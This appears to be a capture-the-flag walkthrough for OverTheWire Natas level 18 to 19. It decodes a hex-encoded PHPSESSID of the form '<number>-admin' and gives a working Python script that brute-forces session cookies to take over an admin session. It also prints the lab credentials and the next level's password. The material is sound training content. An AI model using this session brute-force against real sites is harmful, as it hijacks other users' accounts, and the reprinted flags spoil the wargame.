---
title: "OverTheWire Natas — Level 18 → 19"
description: "A step by step tutorial for OverTheWire Natas Level 18 → 19."
pubDate: "2024-04-01"
slug: "overTheWire-Natas-Level-18-to-19"
category: "Web"
series: "natas"
seriesOrder: 19
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "cookies-sessions", "encoding", "automation"]
officialUrl: "https://overthewire.org/wargames/natas/natas19.html"
comments: true
readingTime: 1
---

## Login

URL: <http://natas19.natas.labs.overthewire.org>  
Credentials: **natas19:tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr**

```bash
# Using curl (optional):
curl -u natas19:tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr 
  http://natas19.natas.labs.overthewire.org/
````

![homepage](/assets/images/natas/level-18-to-19/homepage.jpg)

---

## Task

The page says it reuses level 18’s logic, **but session IDs are no longer sequential**. Goal: obtain an **admin** session and read the next credentials.

---

## A little bit of Theory

After any login we receive a cookie like:

```
PHPSESSID=3235352d61646d696e
```

This looks like **hex-encoded ASCII**. Decoding gives:

```
255-admin
```

So the server’s session key format is `<number>-admin`, then **hexlify**. If we try enough numbers, we’ll hit an existing admin session.

---

## Solution

Bruteforce `PHPSESSID` by hex-encoding `"${id}-admin"`.

```python
import requests, binascii

URL = "http://natas19.natas.labs.overthewire.org"
s = requests.Session()
s.auth = ('natas19', 'tnwER7PdfWkxsG4FNWUtoAZ9VyZTJqJr')

for i in range(1000):  # 0..999 is plenty
    raw = f"{i}-admin".encode()
    sess = binascii.hexlify(raw).decode()
    r = s.get(URL, cookies={"PHPSESSID": sess})
    if "Login as an admin to retrieve" not in r.text:
        print("[+] Admin session found!")
        print(r.text)
        break
```

Notes:

* We don’t need valid username/password — we only need the **right cookie**.
* Stop when the page **doesn’t** show “Login as an admin to retrieve …”.



![output](/assets/images/natas/level-18-to-19/output.jpg)

---

## Password

```
p5mCvP7GS2K6Bmt3gqhM2Fc1A5T8MVyw
```

---

**Troubleshooting**

* Still seeing the login prompt? → Your cookie likely isn’t admin; keep iterating.
* Getting 403s or rate limits? → Add a small `time.sleep(0.05)` between requests.
* Hex looks wrong? → Ensure you `.encode()` then `binascii.hexlify(...).decode()`.

---

**Nice work 🎉** You reversed the session format and snagged the admin creds. Onward to **natas20**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
